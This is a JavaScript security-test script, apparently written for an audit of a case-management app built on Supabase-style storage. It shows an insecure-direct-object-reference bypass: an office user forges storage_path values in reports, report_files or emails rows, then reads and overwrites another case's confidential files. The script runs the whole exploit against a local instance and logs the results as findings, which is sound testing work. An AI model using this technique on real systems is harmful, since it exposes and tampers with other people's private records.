// SEC: storage read policies trust storage_path columns that office staff can write.
// An office employee points a row she controls (reports / emails with case_id null /
// email_attachments) at another case's object and can then download it (D44 bypass).
//
// MODE=report  (local, fully as attacker roles):
//   victim office (office2) uploads cases/<victimCase>/sectest-*.txt to bucket `reports`;
//   attacker office (office) cannot read it; inserts a `reports` row on her own case with
//   storage_path = that object; reads it; deletes her row.
// MODE=email   TARGET_PATH=<email-raw object of a case outside the attacker's scope>
//   attacker inserts an `emails` row with case_id null and raw_storage_path = TARGET_PATH,
//   reads the object, then tries to delete the row (logged for the findings file).
import { jwt, rest, log, short, URL_, ANON, TAG, signIn } from './lib.mjs';
const mode = process.env.MODE || 'report';
const attacker = process.env.ATTACKER || 'office';
const victim = process.env.VICTIM || 'office2';
const aTok = await jwt(attacker);
const aId = (await signIn(attacker)).user.id;

async function getObj(tok, bucket, path) {
  const r = await fetch(`${URL_}/storage/v1/object/authenticated/${bucket}/${path}`, { headers: { apikey: ANON, authorization: `Bearer ${tok}` } });
  const b = await r.text();
  return `${r.status} ${b.slice(0, 120).replace(/\s+/g, ' ')}`;
}

if (mode === 'report') {
  const vTok = await jwt(victim);
  const victimCase = process.env.VICTIM_CASE || 'd0000000-0000-4000-8000-000000000106'; // INV-9, Neel
  const ownCase = process.env.OWN_CASE || 'd0000000-0000-4000-8000-000000000105';       // INV-8, Uma
  const path = `cases/${victimCase}/sectest-${Date.now()}.pdf`;
  const up = await fetch(`${URL_}/storage/v1/object/reports/${path}`, { method: 'POST',
    headers: { apikey: ANON, authorization: `Bearer ${vTok}`, 'content-type': 'application/pdf' }, body: `%PDF-1.4 ${TAG} confidential report draft of victim case` });
  log('victim upload', up.status, (await up.text()).slice(0, 120));
  log('attacker read before', await getObj(aTok, 'reports', path));
  const ins = await rest(aTok, 'POST', 'reports', { body: { case_id: ownCase, version: 900 + Math.floor(Math.random() * 99), storage_path: path, uploaded_by: aId, notes: TAG, status: 'draft' }, headers: { Prefer: 'return=representation' } });
  log('attacker insert reports row', ins.status, short(ins.json, 200));
  log('attacker read after', await getObj(aTok, 'reports', path));
  // sibling: overwrite (upsert) the victim's object while the forged row exists
  const ow = await fetch(`${URL_}/storage/v1/object/reports/${path}`, { method: 'PUT', headers: { apikey: ANON, authorization: `Bearer ${aTok}`, 'content-type': 'application/pdf', 'x-upsert': 'true' }, body: `%PDF-1.4 ${TAG} OVERWRITTEN BY ATTACKER` });
  log('attacker overwrite victim object', ow.status, (await ow.text()).slice(0, 100));
  log('victim reads own object now', await getObj(vTok, 'reports', path));
  // sibling: report_files.storage_path on a harmless own report row
  const own2 = await rest(aTok, 'POST', 'reports', { body: { case_id: ownCase, version: 800 + Math.floor(Math.random() * 99), storage_path: `cases/${ownCase}/${TAG}.pdf`, uploaded_by: aId, notes: TAG, status: 'draft' }, headers: { Prefer: 'return=representation' } });
  const rf = await rest(aTok, 'POST', 'report_files', { body: { report_id: own2.json[0].id, format: 'pdf', storage_path: path }, headers: { Prefer: 'return=representation' } });
  log('attacker insert report_files row', rf.status, short(rf.json, 120));
  await rest(aTok, 'DELETE', `reports?id=eq.${ins.json[0].id}`);
  log('attacker read via report_files only', await getObj(aTok, 'reports', path));
  await rest(aTok, 'DELETE', `reports?id=eq.${own2.json[0].id}`);
  if (ins.json?.[0]?.id) { const d = await rest(aTok, 'DELETE', `reports?id=eq.${ins.json[0].id}`, { headers: { Prefer: 'return=representation' } }); log('attacker delete own row', d.status, short(d.json, 80)); }
} else {
  const target = process.env.TARGET_PATH;
  if (!target) throw new Error('TARGET_PATH required');
  log('attacker read before', await getObj(aTok, 'email-raw', target));
  const ins = await rest(aTok, 'POST', 'emails', { body: { gmail_message_id: `${TAG}-${Date.now()}`, from_address: 'sectest@example.invalid', received_at: new Date().toISOString(), subject: TAG, raw_storage_path: target, status: 'ignored', case_id: null }, headers: { Prefer: 'return=representation' } });
  log('attacker insert emails row', ins.status, short(ins.json, 300));
  log('attacker read after', await getObj(aTok, 'email-raw', target));
  if (ins.json?.[0]?.id) { const d = await rest(aTok, 'DELETE', `emails?id=eq.${ins.json[0].id}`, { headers: { Prefer: 'return=representation' } }); log('attacker delete own row', d.status, short(d.json, 80)); }
}
